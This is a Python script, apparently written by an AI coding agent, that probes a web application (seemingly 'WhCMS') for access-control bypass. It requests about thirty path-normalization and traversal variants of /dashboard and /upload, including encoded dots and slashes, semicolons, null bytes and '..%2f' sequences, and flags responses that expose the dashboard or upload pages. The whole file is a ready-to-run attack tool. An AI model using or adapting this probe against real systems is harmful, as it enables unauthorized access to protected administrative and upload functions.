#!/usr/bin/env python3
import argparse
import json
import urllib.request
import urllib.parse
from pathlib import Path


def req(base, raw_path):
    url = base.rstrip("/") + raw_path
    try:
        opener = urllib.request.build_opener(urllib.request.HTTPRedirectHandler())
        with opener.open(urllib.request.Request(url, headers={"User-Agent": "codex-path-normalize/1.0"}), timeout=8) as r:
            body = r.read().decode("utf-8", "replace")
            return {"status": r.status, "url": r.geturl(), "headers": dict(r.headers.items()), "body": body[:4000]}
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
        return {"status": e.code, "url": url, "headers": dict(e.headers.items()), "body": body[:4000]}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e), "url": url}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_path_normalization_probe.json")
    args = ap.parse_args()
    paths = [
        "/dashboard", "/dashboard/", "/dashboard//", "/Dashboard", "/DASHBOARD",
        "/dashboard.", "/dashboard..", "/dashboard;", "/dashboard;foo", "/dashboard%3bfoo",
        "/dashboard%00", "/dashboard%20", "/dashboard%2f", "/dashboard%2F",
        "/dashboard/%2e", "/dashboard/%2e%2e/login", "/dashboard/%2e%2e/public-key",
        "/%64ashboard", "/dash%62oard", "/%2fdashboard", "//dashboard",
        "/login/..%2fdashboard", "/login/%2e%2e/dashboard",
        "/upload", "/upload/", "/upload%2f", "/upload;foo",
        "/public-key/..%2fdashboard", "/assets/..%2f..%2fdashboard",
    ]
    rows = []
    for p in paths:
        r = req(args.base, p)
        body = r.get("body", "")
        interesting = any(x in body for x in ["Dashboard - WhCMS", "reader /", "whale /", "Realtime", "Upload"])
        rows.append({"path": p, "result": r, "interesting": interesting})
        print(p, "->", r.get("status", r.get("error")), r.get("url"), "interesting", interesting, repr(body[:120]))
    Path(args.out).write_text(json.dumps({"base": args.base, "rows": rows}, indent=2, sort_keys=True), encoding="utf-8")


if __name__ == "__main__":
    main()
